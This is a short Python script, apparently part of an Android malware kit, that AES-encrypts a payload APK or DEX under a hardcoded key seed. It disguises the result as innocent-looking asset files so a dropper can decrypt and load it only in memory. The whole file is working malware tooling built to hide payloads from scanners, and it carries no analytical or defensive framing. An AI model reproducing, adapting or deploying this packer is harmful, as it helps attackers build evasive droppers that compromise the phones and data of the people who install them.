#!/usr/bin/env python3
"""Encrypt payload DEX/APK for clean dropper assets.

Usage:
  python encrypt_payload.py payload.apk  assets/segment-binding.res
  python encrypt_payload.py classes.dex  assets/core.dat

Output is raw binary (looks like random data). Dropper decrypts only in RAM.
Key must match MemDexLoader / native stub.
"""
import sys, os, hashlib
from pathlib import Path

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad
except ImportError:
    print("pip install pycryptodome")
    sys.exit(1)

# Must match Java/native side — change per build
KEY_SEED = b"MickeyMouse-Dropper-2026"

def derive_key(seed: bytes) -> bytes:
    return hashlib.sha256(seed).digest()  # 32 bytes AES-256

def encrypt(data: bytes, key: bytes) -> bytes:
    iv = os.urandom(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    enc = cipher.encrypt(pad(data, 16))
    # magic(4) + iv(16) + ciphertext
    return b"MMD1" + iv + enc

def main():
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(1)
    src, dst = Path(sys.argv[1]), Path(sys.argv[2])
    raw = src.read_bytes()
    key = derive_key(KEY_SEED)
    out = encrypt(raw, key)
    dst.parent.mkdir(parents=True, exist_ok=True)
    dst.write_bytes(out)
    print(f"OK  {src} ({len(raw)} bytes) -> {dst} ({len(out)} bytes)")
    print(f"KEY_SEED={KEY_SEED!r}")
    print(f"SHA256(key)={key.hex()}")

if __name__ == "__main__":
    main()
